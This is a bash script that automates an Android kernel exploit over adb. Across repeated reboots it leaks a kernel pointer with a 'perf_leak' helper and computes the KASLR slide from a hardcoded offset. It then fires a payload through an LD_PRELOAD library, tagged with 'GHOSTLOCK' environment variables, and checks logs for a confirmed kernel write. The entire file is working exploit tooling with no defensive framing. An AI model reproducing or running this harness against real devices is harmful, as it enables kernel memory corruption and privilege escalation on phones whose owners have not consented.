#!/bin/bash
# One payload fire per fresh boot; stop when /proc/sys/kernel/random/boot_id changes.
S="${S:?serial}"
ROUNDS=${ROUNDS:-8}
FIRES=${FIRES:-2}
A="timeout 12 adb -s $S"

wait_dev() { for _ in $(seq 1 40); do $A shell true >/dev/null 2>&1 && return 0; sleep 4; done; return 1; }
bid() { $A shell "cat /proc/sys/kernel/random/boot_id" 2>/dev/null | tr -d '\r'; }

for r in $(seq 1 "$ROUNDS"); do
  $A reboot >/dev/null 2>&1
  wait_dev || { echo "r$r no device"; exit 1; }
  sleep 6
  ip=$($A shell "/data/local/tmp/perf_leak 200" | grep -E '^IP id=21' | head -1 | sed -E 's/.*ip=//' | tr -d '\r')
  [ -n "$ip" ] || { echo "r$r no slide"; continue; }
  sl=$(python3 -c "print('%x' % (0x$ip - 0xffffff800808c148))")
  B0=$(bid)
  echo "r$r slide=$sl boot=$B0"
  for f in $(seq 1 "$FIRES"); do
    $A shell "cd /data/local/tmp && env GHOSTLOCK_SLIDE=$sl GHOSTLOCK_PAYLOAD=1 \
        LD_PRELOAD=/data/local/tmp/preload.so timeout -s KILL 12 id </dev/null >/dev/null 2>&1" >/dev/null 2>&1
    sleep 0.2
    L=$($A shell "ls -t /data/local/tmp/log_*.txt 2>/dev/null | head -1" | tr -d '\r')
    pf=$($A shell "grep -E 'post-fire|CONFIRMED' $L 2>/dev/null | tail -1" | tr -d '\r')
    B1=$(bid)
    echo "  f$f: $pf"
    if [ -n "$B1" ] && [ "$B1" != "$B0" ]; then echo "  CHANGED -> $B1"; exit 0; fi
    case "$pf" in
      *CONFIRMED*) echo "  *** WRITE CONFIRMED ***"; exit 0;;
    esac
    sleep 1
  done
done
echo "no write"
exit 2
